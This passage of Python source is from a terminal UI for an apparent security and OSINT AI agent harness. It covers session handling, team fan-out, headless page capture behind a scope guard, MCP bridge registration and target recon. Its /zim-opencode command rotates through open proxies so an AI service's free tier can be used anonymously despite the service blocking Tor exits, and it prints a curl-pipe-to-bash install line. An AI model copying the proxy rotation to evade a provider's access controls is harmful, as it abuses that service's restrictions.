            dock = self.query_one("#bottom-dock", Vertical)
        except Exception as e:  # noqa: BLE001 - tearing down
            self._sys_line(f"could not mount the session: {e}", warn=True)
            return

        loop = LoopRail(self.palette, classes=cls)
        todo = TodoRail(self.palette, classes=cls)
        chat = ChatPane(self.palette, rain=self.rain_on, classes=cls)
        tele = TelemetryRail(self.palette,
                             total_context=session.cfg.context_window,
                             classes=cls)
        bar = StatusBar(self.palette, classes=cls)
        for widget in (loop, todo, chat, tele, bar):
            widget.add_class("-sess-hidden")

        # `before`/`after` rather than a bare mount: the panes between the
        # transcript and the rails (image, rce, pentest, zim) must stay where
        # they are, and the session rail must stay at the bottom of the right
        # column. Mounting at the end of each container would put the new
        # transcript after the image pane and the new telemetry after the
        # session list.
        try:
            await left.mount(loop)
            await left.mount(todo)
            await main.mount(chat, before=self._image_pane())
            await right.mount(tele, before=self.query_one("#session-rail", SessionRail))
            await dock.mount(bar, before=self.query_one("#input", Input))
        except Exception as e:  # noqa: BLE001
            self._sys_line(f"could not mount the session: {e}", warn=True)
            return
        self._bind_session_widgets(session)
        # The splash belongs to the session, not the app: a new session with an
        # empty transcript should look like a new session, not like a blank one.
        try:
            from rich.align import Align
            from .banner import splash_mark
            mark = splash_mark(self.palette, model=session.cfg.display_model,
                               base_url=session.cfg.base_url)
            if session.chat is not None:
                session.chat.write_block(Align.center(mark))
        except Exception:  # noqa: BLE001
            pass

    def _cmd_sessions(self, args=None) -> None:
        """/sessions — the open sessions, what each is doing, and how to switch."""
        p = self.palette
        t = Text()
        t.append("  SESSIONS\n\n", style=f"bold {p.accent}")
        active = self.book.shown()
        for index, session in enumerate(self.book, start=1):
            here = session.uid == active.uid
            state = session.state()
            colour = {"hacking": p.accent, "busy": p.primary,
                      "idle": p.dim}.get(state, p.dim)
            t.append("  ▌" if here else "   ", style=f"bold {p.accent}")
            t.append(f"{session.glyph()} ", style=f"bold {colour}")
            t.append(f"{index} ", style=f"bold {p.accent}" if here else f"bold {p.dim}")
            t.append(session.label, style=f"bold {p.accent}" if here else p.primary)
            t.append(f"  {state}", style=colour)
            t.append(f"  · {session.cfg.display_model}", style=p.dim)
            t.append(f"  · {session.cfg.mode}", style=p.dim)
            t.append("\n")
            t.append("     ", style=p.dim)
            t.append(session.summary(), style=p.dim)
            if session.hunt_run is not None:
                t.append(f"  · {getattr(session.hunt_run, 'target', '')}", style=p.dim)
            t.append("\n")
        t.append("\n  /session <n> to switch · /new-session to add one · "
                 "/close-session <n> to close\n", style=p.dim)
        self._chat_pane().write_block(t)

    def _cmd_session(self, args=None) -> None:
        """/session <n|name> — switch to a session by row number or name."""
        wanted = " ".join(str(a) for a in (args or [])).strip()
        if not wanted:
            self._cmd_sessions()
            return
        session = self.book.by_name(wanted)
        if session is None:
            self._sys_line(
                f"no session called {wanted!r} — /sessions lists them", warn=True)
            return
        if session.uid == self.book.shown().uid:
            self._sys_line(f"already in {session.label}", ok=True)
            return
        self._switch_session(session)

    def _cmd_rename_session(self, args=None) -> None:
        """/rename-session <name> — name the session you are in."""
        name = " ".join(str(a) for a in (args or [])).strip()
        if not name:
            self._sys_line("usage: /rename-session <name>", warn=True)
            return
        session = self.book.shown()
        old = session.label
        session.name = name
        self._refresh_session_rail()
        try:
            self.query_one(HeaderBar).set_session(
                name if len(self.book) > 1 else "")
        except Exception:  # noqa: BLE001
            pass
        self._sys_line(f"session renamed: {old} → {name}", ok=True)

    def _cmd_close_session(self, args=None) -> None:
        """/close-session [n|name] — close a session. The last one stays.

        Closing a session with work in flight cancels that work first: a turn
        whose widgets are gone would keep writing into a transcript nobody can
        see, and a campaign whose session is gone would keep running with no
        way to stop it.
        """
        wanted = " ".join(str(a) for a in (args or [])).strip()
        if wanted:
            session = self.book.by_name(wanted)
            if session is None:
                self._sys_line(f"no session called {wanted!r}", warn=True)
                return
        else:
            session = self.book.shown()

        if len(self.book) <= 1:
            self._sys_line(
                "this is the only session — /new-session first, or /exit to "
                "leave the harness", warn=True)
            return

        label = session.label
        # Stop anything running in it before the widgets go.
        try:
            self.workers.cancel_group(self, session.group)
        except Exception:  # noqa: BLE001
            pass
        if session.hunt_stop is not None:
            try:
                session.hunt_stop.set()
            except Exception:  # noqa: BLE001
                pass
        session.cancelled = True

        for widget in (session.chat, session.bar, session.loop, session.todo,
                       session.tele):
            if widget is None:
                continue
            try:
                widget.remove()
            except Exception:  # noqa: BLE001
                pass

        if not self.book.close(session):
            self._sys_line("could not close that session", warn=True)
            return
        self._refresh_session_rail()
        # Always re-show, even when the closed session was not the one on
        # screen: the *count* changed, and the header only names the session
        # when there is more than one — so closing the other one has to take
        # the name back off.
        #
        # `shown()`, not `current()`: the session that survives is the one the
        # book now points at, and the confirmation belongs in its transcript.
        survivor = self.book.shown()
        self._show_session(survivor)
        with sessions_mod.in_session(survivor.uid):
            self._sys_line(f"session closed: {label}", ok=True)

    def _cmd_panes(self, args=None) -> None:
        """Re-open this session under tmux so ctrl+b h/v work.

        The prefix keys are tmux bindings, not ZimZilla bindings, so they only
        exist in a session tmux started — which is why pressing ctrl+b h in an
        ordinary session just types an `h`. Nothing inside the running app can
        fix that: tmux needs the terminal, and the app is holding it. So this
        saves the conversation, asks to exit, and lets `__main__` relaunch once
        the terminal is free.
        """
        from .. import panes as _panes

        if _panes.current_session() is not None:
            self._sys_line(
                "already in a ZimZilla pane — ctrl+b h splits right, "
                "ctrl+b v splits down",
                ok=True,
            )
            return
        if not _panes.tmux_available():
            self._sys_line(
                "tmux is not installed — `sudo apt install tmux` first", warn=True
            )
            return

        # Keep the conversation across the relaunch. A save failure is not fatal
        # — panes still work — so it is reported and the relaunch continues
        # rather than the command dying on a read-only home.
        resume = None
        try:
            resume = str(session_mod.save(self.cfg, self.agent, "panes"))
            self._sys_line("saving the conversation…", ok=True)
        except Exception as e:  # noqa: BLE001
            self._sys_line(
                f"could not save the conversation ({e}) — relaunching without it",
                warn=True,
            )

        self._sys_line(
            "relaunching under tmux — ctrl+b h splits right, ctrl+b v splits down",
            ok=True,
        )
        # Handed back as the app's exit value; __main__ does the relaunch.
        self.exit(_panes.Relaunch(resume=resume))

    # ---- /zim-opencode ----------------------------------------------------
    def _set_hunt_spinner(self, on: bool) -> None:
        """Start or stop the proxy-hunt animation (UI thread)."""
        pane = self._chat_pane()
        self._hunt_frame = 0
        if on:
            if pane is not None:
                pane.set_spinner(f"{_HUNT_FRAMES[0]}  {_HUNTING}")
            if self._hunt_timer is None:
                self._hunt_timer = self.set_interval(0.12, self._pulse_hunt_spinner)
        else:
            if self._hunt_timer is not None:
                self._hunt_timer.stop()
                self._hunt_timer = None
            if pane is not None:
                pane.clear_spinner()

    def _pulse_hunt_spinner(self) -> None:
        """Advance the spinner.

        Driven by a UI timer rather than by the worker's progress callbacks on
        purpose: the worker blocks for tens of seconds at a time inside a single
        socket call, so a callback-driven animation would freeze for exactly the
        stretch the operator is waiting through and staring at.
        """
        if self._hunt_timer is None:
            return
        self._hunt_frame = (self._hunt_frame + 1) % len(_HUNT_FRAMES)
        pane = self._chat_pane()
        if pane is not None:
            pane.set_spinner(f"{_HUNT_FRAMES[self._hunt_frame]}  {_HUNTING}")

    @session_work(exclusive=True, thread=True)
    def _zim_opencode_worker(self, args: list[str], model: str | None,
                             refresh: bool = False) -> None:
        """Rotate, prove the route, then hand the terminal to opencode.

        Runs on a worker thread because both the pool build and the pre-flight
        turn block on sockets for tens of seconds — doing that on the UI thread
        would freeze the app with no explanation.

        The terminal hand-off itself must happen on the *UI* thread, so the
        worker stops at the point of launching and calls back into
        :meth:`_zim_opencode_launch`.
        """
        binary = oc_mod.find_binary()
        if binary is None:
            self.call_from_thread(self._sys_line,
                                  "opencode not found - install it please !", True, False)
            return

        # Deliberately no counts and no addresses on screen: how many proxies
        # there are says nothing useful (a pool of 24 ran 12% usable at one
        # point and 79% at another), and an address that has not been proven
        # yet is noise at best and a misleading failure at worst. Only the
        # phases are shown, and the proxy is named once it works.
        self.call_from_thread(self._sys_line, _HUNTING, ok=True)
        self.call_from_thread(self._set_hunt_spinner, True)

        pool = oc_mod.get_pool(refresh=refresh, binary=binary,
                               model=model or oc_mod.DEFAULT_MODEL)
        proxy = None
        if pool.proxies:
            proxy, note = oc_mod.find_working_proxy(
                binary, model=model or oc_mod.DEFAULT_MODEL,
                attempts=8, pool=pool)
        else:
            note = "no proxies in the pool"

        self.call_from_thread(self._set_hunt_spinner, False)

        if proxy is None:
            # Say why rather than opening a TUI that will fail on its first
            # message. `note` distinguishes "no proxies" from "the model id is
            # retired", which need different fixes.
            self.call_from_thread(
                self._sys_line,
                f"could not find a working route ({note}) — "
                "try /zim-opencode again, or --model <id>", True, False)
            return
        self.call_from_thread(self._zim_opencode_launch, binary, proxy, args, model)

    def _zim_opencode_launch(self, binary: str, proxy, args: list[str],
                             model: str | None) -> None:
        """Suspend the TUI, run opencode in the freed terminal, then resume.

        ``suspend`` is what makes this possible at all: opencode's TUI wants the
        terminal, and ZimZilla is holding it. Suspending hands the real terminal
        back exactly as it was, so opencode draws to a clean screen and the
        operator gets its full interface — then ZimZilla redraws over it when
        the child exits.
        """
        # The exit IP is a courtesy, not a promise: these proxies are flaky
        # per-request, so the launch can succeed and the follow-up lookup still
        # fail. When it does, say only what is known rather than printing
        # "(exit None)" — which reads like a failure at the exact moment the
        # route just proved itself.
        ip = oc_mod.probe_exit_ip(proxy) if proxy is not None else None
        if proxy is None:
            where = "your own address"
        elif ip:
            where = f"{proxy.url} (exit {ip})"
        else:
            where = proxy.url
        self._sys_line(f"opening opencode through {where} — quit it to come back", ok=True)

        # The alias is (re)written here rather than at install time so a moved
        # checkout re-points itself, and so a session that never runs this
        # command leaves no file behind.
        ok, detail = oc_mod.install_alias()
        if ok:
            self._sys_line(f"{oc_mod.ALIAS} → {detail}", ok=True)
        else:
            self._sys_line(f"could not install {oc_mod.ALIAS}: {detail}", warn=True)

        try:
            with self.suspend():
                rc = oc_mod.run(proxy, binary, args=args, model=model,
                                cwd=str(self.cfg.workdir))
        except Exception as e:  # noqa: BLE001
            self._sys_line(f"opencode could not start: {type(e).__name__}: {e}", warn=True)
            return
        if rc != 0:
            self._sys_line(f"opencode exited with status {rc}", warn=True)
        else:
            self._sys_line("back in zimzilla", ok=True)
        self.refresh(layout=True)

    def _cmd_zim_opencode(self, args: list[str]) -> None:
        """/zim-opencode [--model <id>] [--refresh] [-- <opencode args>]

        Opens opencode behind a rotating IP, with no account and no key: its
        free models are reachable anonymously, and the only obstacle is that the
        free tier refuses Tor exits — hence an ordinary HTTP proxy pool rather
        than Tor.
        """
        model = None
        refresh = False
        passthrough: list[str] = []
        i = 0
        while i < len(args):
            a = args[i]
            if a == "--model" and i + 1 < len(args):
                model = args[i + 1]
                i += 2
                continue
            if a == "--refresh":
                refresh = True
                i += 1
                continue
            # Everything after `--` goes to opencode untouched, so its own
            # flags stay reachable without this parser having to know them.
            if a == "--":
                passthrough.extend(args[i + 1:])
                break
            passthrough.append(a)
            i += 1

        if oc_mod.find_binary() is None:
            # The exact wording asked for, plus the install lines that actually
            # work — a bare "install it" leaves the operator hunting for the
            # right package manager.
            self._sys_line("opencode not found - install it please !", warn=True)
            self._sys_line("  curl -fsSL https://opencode.ai/install | bash", warn=True)
            self._sys_line("  or: mise use -g opencode   ·   brew install opencode", warn=True)
            return

        if refresh:
            self._sys_line("refreshing the proxy pool…")
        self._zim_opencode_worker(passthrough, model, refresh)


    def _cmd_load(self, args) -> None:
        p = self.palette
        if not args:
            listing = session_mod.list_sessions(self.cfg)
            t = Text()
            t.append("  SAVED SESSIONS\n\n", style=f"bold {p.accent}")
            if not listing:
                t.append("  (none)\n", style=p.dim)
            for s in listing[:20]:
                ts = datetime.fromtimestamp(s["saved_at"]).strftime("%Y-%m-%d %H:%M")
                t.append(f"  {s['file']:<34}", style=p.primary)
                t.append(f"{ts}  {s['model']}  {s['messages']} msgs\n", style=p.dim)
            t.append("\n  usage: /load <name>\n", style=p.dim)
            self._chat_pane().write_block(t)
            return
        ok, msg = session_mod.load(self.cfg, self.agent, args[0])
        if ok:
            self.query_one(HeaderBar).set_model(self.cfg.display_model)
            self._status_bar().model = self.cfg.display_model
            self._sys_line(msg, ok=True)
        else:
            self._sys_line(msg, warn=True)

    @session_work(exclusive=True)
    async def _cmd_compact(self) -> None:
        self.busy = True
        bar = self._status_bar()
        chat = self._chat_pane()
        # The manual command gets the same animation as the automatic one: it is
        # the same operation with the same silence from the summariser, and the
        # operator who typed /compact is the one most in need of seeing it move.
        window = self.agent.context_window()
        used = self.agent._last_input_tokens
        chat.compact_begin(used=used, window=window,
                           threshold=self.agent.compact_threshold(window),
                           trigger="threshold")
        tele = self._telemetry_rail()
        if tele is not None:
            tele.set_compacting(True)
        self._start_compact_animation()
        bar.set_activity("compacting history", busy=True, hold=True)
        self._sys_line("compacting conversation…")
        ok, result = False, "the compaction request raised before answering"
        try:
            ok, result = await self.agent.compact()
        finally:
            # The timer is deliberately NOT stopped here: `compact_end` leaves
            # the finished panel up for COMPACT_LINGER seconds, and the timer is
            # what closes it. It stops itself on the first tick after that.
            chat.compact_end(ok, result, used=used,
                             after=self.agent.history_tokens() if ok else 0)
            if tele is not None:
                tele.set_compacting(False)
            self.busy = False
            bar.set_activity("idle", busy=False)
            bar.render_bar()
            self.query_one("#input", Input).focus()
        p = self.palette
        if ok:
            t = Text()
            t.append("  ✔ history compacted\n\n", style=f"bold {p.accent}")
            t.append(result, style=p.primary)
            self._chat_pane().write_block(t)
        else:
            self._sys_line(f"compact failed: {result}", warn=True)

    # ---- /team ------------------------------------------------------------
    def _cmd_team(self, args) -> None:
        """/team <task> — plan, fan out, synthesise. Long-running, so it runs
        as a worker like _cmd_compact rather than inline."""
        task = " ".join(args).strip() if args else ""
        if not task:
            self._sys_line("usage: /team <task>", warn=True)
            return
        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return
        self._run_team(task)

    @session_work(exclusive=True)
    async def _run_team(self, task: str) -> None:
        p = self.palette
        chat = self._chat_pane()
        bar = self._status_bar()
        if chat is None or bar is None:
            return

        self.busy = True
        self._cancelled = False
        self._set_rain(False)
        self._team_tokens = (0, 0, 0.0)   # fresh run, fresh team totals

        # name -> (index, colour). Built from the roster so a worker keeps one
        # colour for its whole run, and every one of its lines is tagged with it.
        colors: dict[str, str] = {}
        counter = {"running": 0, "total": 0}

        async def on_event(ev: dict) -> None:
            if self._cancelled:
                return
            etype = ev.get("type")

            if etype == "team_plan":
                for i, w in enumerate(ev.get("workers") or []):
                    colors[w["name"]] = agent_color(i, p)
                counter["total"] = len(ev.get("workers") or [])
                if ev.get("summary"):
                    self._sys_line(ev["summary"])
                if not ev.get("workers"):
                    self._sys_line(
                        "no team needed — running it directly" if ev.get("parsed")
                        else "could not read a roster — running it directly",
                        warn=True,
                    )
                else:
                    names = ", ".join(w["name"] for w in ev["workers"])
                    self._sys_line(f"launching {len(ev['workers'])} agents — {names}", ok=True)

            elif etype == "team_start":
                counter["running"] += 1
                col = colors.get(ev["name"], p.accent)
                brief = ev.get("brief", "")
                if len(brief) > 96:
                    brief = brief[:95] + "…"
                chat.write_block(R.agent_event_line(ev["name"], col, "▸", brief, p))
                bar.set_activity(
                    f"team {counter['running']}/{counter['total'] or '?'}", busy=True)

            elif etype == "team_text":
                col = colors.get(ev["name"], p.accent)
                chat.write_block(R.agent_line(ev["name"], ev["text"], col, p))

            elif etype == "team_tool":
                col = colors.get(ev["name"], p.accent)
                chat.write_block(R.agent_event_line(
                    ev["name"], col, ev.get("tool", "?"),
                    tools_mod.summarise_call(ev.get("tool", ""), ev.get("args") or {}, self.cfg),
                    p))

            elif etype == "team_result":
                col = colors.get(ev["name"], p.accent)
                output = (ev.get("output") or "").strip().splitlines()
                first = output[0][:96] if output else "(no output)"
                if len(output) > 1:
                    first += f"  … +{len(output) - 1} lines"
                chat.write_block(R.agent_event_line(
                    ev["name"], col, "✔" if ev.get("ok") else "✘", first, p,
                    ok=bool(ev.get("ok"))))

            elif etype == "team_done":
                counter["running"] = max(0, counter["running"] - 1)
                col = colors.get(ev["name"], p.accent)
                if ev.get("ok"):
                    detail = f"done · ${ev.get('cost', 0.0):.4f}"
                else:
                    detail = f"failed — {ev.get('error', 'unknown')}"
                chat.write_block(R.agent_event_line(
                    ev["name"], col, "■", detail, p, ok=bool(ev.get("ok"))))
                bar.set_activity(
                    f"team {counter['running']}/{counter['total'] or '?'}", busy=True)

            elif etype == "team_end":
                # Bank the workers' usage so the synthesis turn's `usage` events
                # add to it rather than replacing it.
                self._team_tokens = (
                    ev.get("input") or 0,
                    ev.get("output") or 0,
                    ev.get("cost") or 0.0,
                )
                bar.input_tokens = self.agent.session_input_tokens + self._team_tokens[0]
                bar.output_tokens = self.agent.session_output_tokens + self._team_tokens[1]
                bar.cost = self.agent.session_cost + self._team_tokens[2]
                bar.render_bar()

        spinner = asyncio.create_task(self._verb_spinner())
        chat.write_block(R.turn_marker(self.agent.turn_count + 1, p))
        chat.write_block(R.user_prompt_block(f"⚑ team: {task}", p))
        self._sys_line("analysing the task…")

        try:
            results = await team_mod.run_team(
                self.cfg, task,
                on_event=on_event,
                agent_factory=self._team_agent_factory,
            )
            if self._cancelled:
                return

            if not results:
                # No roster — do the task the ordinary way, on the main agent.
                # The planner cost a team, not the task.
                bar.set_activity("working", busy=True)
                async for ev in self.agent.run_turn(task):
                    if self._cancelled:
                        break
                    await self._handle_event(ev)
                return

            # ---- synthesis: the main brain folds the reports into one answer.
            good = sum(1 for r in results if r.ok)
            self._sys_line(f"synthesising {good}/{len(results)} results…")
            bar.set_activity("synthesising", busy=True)
            prompt = team_mod.synthesis_prompt(task, results)
            async for ev in self.agent.run_turn(prompt):
                if self._cancelled:
                    break
                await self._handle_event(ev)

        except asyncio.CancelledError:
            raise
        except Exception as e:  # noqa: BLE001
            chat.write_block(R.error_block(f"team failed: {type(e).__name__}: {e}", p))
        finally:
            spinner.cancel()
            self.busy = False
            chat.clear_stream()
            chat.card_finish()
            self._stream_buf = ""
            bar.set_activity("idle", busy=False)
            bar.turns = self.agent.turn_count
            bar.model = self.cfg.display_model
            bar.render_bar()
            self._sync_rails()
            # The workers' spend, same contract as the hunt's: the bar adds
            # `_team_tokens` in, and the ledger has to as well or a fan-out
            # across ten agents records only the synthesis turn.
            self._record_extra_usage(self._team_tokens, "team")
            self._set_rain(self.rain_on and not any(
                other.busy for other in self.book))
            if self._cancelled:
                self.agent.cancel_turn()
                self._sys_line("team interrupted", warn=True)
            self.query_one("#input", Input).focus()

    # ---- see --------------------------------------------------------------
    def _cmd_see(self, args) -> None:
        """/see <url> [question] — look at a page the way a person does.

        A router like ``/osint``: the browser work happens in a worker (it is
        seconds of Chromium), and the result is handed to the main agent as one
        normal turn with the screenshots attached. Nothing about the turn is
        special after that — same tools, same scope guard, same Ctrl+C — which
        means the model can call ``browse`` again for a link it saw, or
        ``watch_video`` for a video on the page.
        """
        if not args:
            self._sys_line(
                "usage: /see <url> [question]  — renders the page and attaches "
                "its screenshots", warn=True)
            return
        url = str(args[0]).strip()
        question = " ".join(str(a) for a in args[1:]).strip()
        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return
        try:
            clean = browser_mod.normalise_url(url)
        except browser_mod.BrowserError as e:
            self._sys_line(str(e), warn=True)
            return
        from urllib.parse import urlsplit
        host = urlsplit(clean).hostname or ""
        allowed, reason = self.agent.scope.allows(host)
        if not allowed:
            self._sys_line(
                f"⛔ BLOCKED — SCOPE GUARD — {host}: {reason}", warn=True)
            return
        # A capture takes seconds, and a normal message sent during it would
        # start a second turn in the same transcript. Holding `busy` (and using
        # a work group of its own) keeps the session single-threaded.
        self.busy = True
        bar = self._status_bar()
        if bar is not None:
            bar.set_activity(f"seeing {host}", busy=True)
        self._sys_line(f"opening {clean} in a headless browser…")
        self._see_worker(clean, question)

    @session_work(exclusive=True, thread=True, group="see")
    def _see_worker(self, url: str, question: str) -> None:
        """The blocking half: render the page, then hand it back to the UI."""
        from urllib.parse import urlsplit
        host = urlsplit(url).hostname or ""
        outdir = browser_mod.evidence_dir(self.cfg.state_dir, host)
        try:
            cap = browser_mod.capture(
                url, outdir, scroll=2, wait_ms=1500,
                full_page=True, include_comments=True)
        except Exception as e:  # noqa: BLE001 - a page must not kill the app
            cap = browser_mod.Capture(url=url, error=f"{type(e).__name__}: {e}")
        self.call_from_thread(self._see_done, cap, question)

    def _see_done(self, cap, question: str) -> None:
        """The UI half: show what was captured, then ask the model about it."""
        p = self.palette
        chat = self._chat_pane()
        # The capture is over whether it worked or not; `_run_turn` takes the
        # busy flag from here.
        self.busy = False
        bar = self._status_bar()
        if bar is not None:
            bar.set_activity("idle", busy=False)
        if not cap.ok:
            self._sys_line(f"/see failed: {cap.error}", warn=True)
            self.query_one("#input", Input).focus()
            return
        t = Text()
        t.append("  ◈ SEE       ", style=f"bold {p.accent}")
        t.append((cap.title or "(no title)")[:110] + "\n", style=p.primary)
        t.append("  ◈ URL       ", style=f"bold {p.accent}")
        t.append(cap.final_url or cap.url, style=p.dim)
        t.append("\n  ◈ CAPTURED  ", style=f"bold {p.accent}")
        t.append(
            f"{len(cap.screenshots)} screenshot(s) · {len(cap.comments)} "
            f"comment(s) · {len(cap.images)} image(s) · "
            f"{len(cap.videos)} video(s) · {len(cap.gifs)} GIF(s)\n",
            style=p.dim)
        if cap.attachments:
            t.append("  ◈ EVIDENCE  ", style=f"bold {p.accent}")
            t.append(str(cap.attachments[0].parent) + "\n", style=p.dim)
        if cap.gated:
            t.append("  ◈ GATED     ", style=f"bold {p.amber}")
            t.append(
                "a login or consent wall is covering the content — export "
                "cookies to ~/.zimzilla/browser/cookies.json to see it as you "
                "do\n", style=p.dim)
        chat.write_block(t)

        instruction = question or (
            "Describe what is on this page as a human would see it: what the "
            "page is, what is visible, and anything notable. If it is a video "
            "or a post, name the title, the creator and what the content "
            "shows. If the page is gated or empty, say so plainly."
        )
        prompt = (
            "You are looking at a live web page through a real browser. The "
            "screenshots are attached to this message; the rendered page's "
            "text, media and comments follow.\n\n"
            f"{cap.report(max_text=12000)}\n\n"
            f"TASK: {instruction}\n\n"
            "Answer from what you can actually see and read. Use browse for "
            "another URL on the page, view_image to look at a screenshot more "
            "closely, or watch_video to sample a video's frames. Do not claim "
            "to have watched a video you only saw a page for."
        )
        label = cap.final_url or cap.url
        if len(label) > 70:
            label = label[:69] + "…"
        self._run_turn(
            prompt,
            display=f"⚑ /see {label}",
            image_paths=[str(p) for p in cap.attachments],
        )

    # ---- connect ----------------------------------------------------------
    def _cmd_connect(self, args) -> None:
        """/connect — generate or register an MCP bridge for an application."""
        p = self.palette
        if not args:
            self._connect_list()
            return
        first = str(args[0]).strip()
        rest = [str(a) for a in args[1:]]

        if first.lower() in ("list", "status"):
            self._connect_list()
            return

        if first.lower() == "remove":
            name = rest[0] if rest else ""
            if not name:
                self._sys_line("usage: /connect remove <name>", warn=True)
                return
            try:
                changed = connect_mod.remove(name)
            except Exception as e:  # noqa: BLE001
                self._sys_line(f"connect: {type(e).__name__}: {e}", warn=True)
                return
            if changed:
                self._sys_line(f"removed {name} from MCP and the bridge directory",
                               ok=True)
            else:
                self._sys_line(f"no bridge or MCP server named {name!r}",
                               warn=True)
            return

        if first in ("--url", "-u"):
            if not rest:
                self._sys_line("usage: /connect --url <url> [name]", warn=True)
                return
            url = rest[0]
            name = rest[1] if len(rest) > 1 else (
                (url.split("//")[-1].split("/")[0].split(":")[0] or "remote"))
            try:
                cfg = mcp_mod.ServerConfig(name=connect_mod._safe_name(name),
                                           url=url, enabled=True, timeout=120.0)
                servers = [s for s in mcp_mod.load_config()
                           if s.name != cfg.name] + [cfg]
                mcp_mod.save_config(servers)
            except Exception as e:  # noqa: BLE001
                self._sys_line(f"connect: {type(e).__name__}: {e}", warn=True)
                return
            self._sys_line(f"registered remote MCP {cfg.name} — {url}", ok=True)
            self._connect_worker(cfg)
            return

        if first in ("--command", "-c"):
            if len(rest) < 2:
                self._sys_line(
                    "usage: /connect --command <name> <command> [args...]",
                    warn=True)
                return
            name, command = rest[0], rest[1:]
            try:
                cfg = mcp_mod.ServerConfig(
                    name=connect_mod._safe_name(name), command=command[0],
                    args=command[1:], enabled=True, timeout=120.0)
                servers = [s for s in mcp_mod.load_config()
                           if s.name != cfg.name] + [cfg]
                mcp_mod.save_config(servers)
            except Exception as e:  # noqa: BLE001
                self._sys_line(f"connect: {type(e).__name__}: {e}", warn=True)
                return
            self._sys_line(f"registered MCP {cfg.name} — {command[0]}", ok=True)
            self._connect_worker(cfg)
            return

        replace = any(a in ("--replace", "-f") for a in args)
        positional = [a for a in args if a not in ("--replace", "-f")]
        spec = positional[0]
        # Join the rest: a project path may contain spaces, and the TUI splits
        # on whitespace without a shell to quote it for us.
        project = " ".join(positional[1:]) if len(positional) > 1 else ""
        try:
            entry, info = connect_mod.create_bridge(
                spec, project=project, replace=replace)
        except connect_mod.ConnectError as e:
            self._sys_line(str(e), warn=True)
            return
        except Exception as e:  # noqa: BLE001
            self._sys_line(f"connect: {type(e).__name__}: {e}", warn=True)
            return
        t = Text()
        t.append("  ◈ BRIDGE     ", style=f"bold {p.accent}")
        t.append(entry.name + "  ", style=f"bold {p.primary}")
        t.append(f"({info['config']['adapter']})\n", style=p.dim)
        t.append("  ◈ SERVER     ", style=f"bold {p.accent}")
        t.append(info["server"] + "\n", style=p.dim)
        if info["config"].get("project"):
            t.append("  ◈ PROJECT    ", style=f"bold {p.accent}")
            t.append(str(info["config"]["project"]) + "\n", style=p.dim)
        t.append("  ◈ MCP        ", style=f"bold {p.accent}")
        t.append("registered in ~/.zimzilla/mcp.json; connecting…\n",
                 style=p.dim)
        self._chat_pane().write_block(t)
        self._connect_worker(entry)

    def _connect_list(self) -> None:
        p = self.palette
        t = Text()
        t.append("  MCP BRIDGES\n\n", style=f"bold {p.accent}")
        bridges = connect_mod.list_bridges()
        if bridges:
            for info in bridges:
                mark = "◉" if info.name in mcp_mod.registry().clients else "○"
                t.append(f"  {mark} {info.name:<14}", style=f"bold {p.primary}")
                t.append(f"{info.adapter:<10} {info.app:<14}", style=p.dim)
                if info.project:
                    t.append(Path(info.project).name, style=p.dim)
                t.append("\n")
        else:
            t.append("  no generated bridges yet\n", style=p.dim)
        try:
            servers = mcp_mod.load_config()
        except mcp_mod.MCPError as e:
            self._sys_line(f"mcp.json: {e}", warn=True)
            servers = []
        other = [s for s in servers if s.name not in {b.name for b in bridges}]
        if other:
            t.append("\n  CONFIGURED MCP\n", style=f"bold {p.accent}")
            for s in other:
                mark = "◉" if s.name in mcp_mod.registry().clients else "○"
                where = s.url or (s.command + (" " + " ".join(s.args) if s.args else ""))
                t.append(f"  {mark} {s.name:<14}", style=f"bold {p.primary}")
                t.append(where[:60] + "\n", style=p.dim)
        t.append("\n  /connect kdenlive [project]   Kdenlive timeline + render\n",
                 style=p.dim)
        t.append("  /connect <app>                desktop bridge\n", style=p.dim)
        t.append("  /connect --url <url>          existing remote MCP\n", style=p.dim)
        t.append("  /connect --command <name> <cmd...>  existing stdio MCP\n",
                 style=p.dim)
        t.append("  /connect remove <name>        remove a bridge\n", style=p.dim)
        self._chat_pane().write_block(t)

    @session_work(exclusive=True, thread=True, group="connect")
    def _connect_worker(self, cfg) -> None:
        ok, detail, tools = connect_mod.connect(cfg)
        self.call_from_thread(self._connect_done, cfg, ok, detail, tools)

    def _connect_done(self, cfg, ok: bool, detail: str, tools: list[str]) -> None:
        if not ok:
            self._sys_line(f"MCP {cfg.name}: {detail}", warn=True)
            return
        self._sys_line(
            f"MCP {cfg.name} connected — {len(tools)} tool(s); they join the "
            f"tool set from the next message", ok=True)
        if tools:
            prefix = f"mcp_{cfg.name}_"
            short = [t[len(prefix):] if t.startswith(prefix) else t
                     for t in tools]
            self._sys_line("  " + ", ".join(short[:10])
                           + (" …" if len(short) > 10 else ""))
        self._sys_line("  tools stay gated; /mcp tools to inspect")

    # ---- osint ------------------------------------------------------------
    def _cmd_osint(self, args) -> None:
        """/osint [kind] <target> — recon on a declared target.

        A router, not an engine: pick the kind, validate the target, open a
        case directory, then hand that kind's playbook to the main agent as a
        single turn. The playbook is long, so the transcript shows the short
        `/osint email <target>` label while the agent receives the briefing
        behind it — see _run_turn's `display`.
        """
        p = self.palette

        # Bare `/osint` → the menu, so the surface is discoverable without the
        # README.
        if not args:
            self._osint_menu()
            return

        kind_name = args[0].lower()
        kind = osint_mod.OSINT_KINDS.get(kind_name)
        if kind is None:
            self._sys_line(
                f"unknown osint kind: {kind_name} — try "
                + " | ".join(osint_mod.KIND_ORDER),
                warn=True,
            )
            return

        target = " ".join(args[1:]).strip()

        if not kind.built:
            # Name the kinds that *do* work rather than the one that does not:
            # the list grows every time a playbook lands, and a hard-coded
            # "email is the one that works" goes stale the moment it does.
            live = " ".join(n for n in osint_mod.KIND_ORDER
                            if osint_mod.OSINT_KINDS[n].built)
            self._sys_line(
                f"/osint {kind.name} is not built yet — try: {live}",
                warn=True,
            )
            return

        if not target:
            self._sys_line(f"usage: /osint {kind.name} <{kind.target_label}>", warn=True)
            return

        ok, err = osint_mod.validate(kind, target)
        if not ok:
            self._sys_line(
                f"usage: /osint {kind.name} <{kind.target_label}>  ({err})", warn=True
            )
            return

        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return

        case = osint_mod.case_dir(self.cfg, kind, target)
        prompt = osint_mod.build_prompt(kind, target, case)
        label = osint_mod.normalise(kind, target)

        t = Text()
        t.append("  ◈ CASE      ", style=f"bold {p.accent}")
        t.append(f"{kind.name} · {label}\n", style=p.primary)
        t.append("  ◈ EVIDENCE  ", style=f"bold {p.accent}")
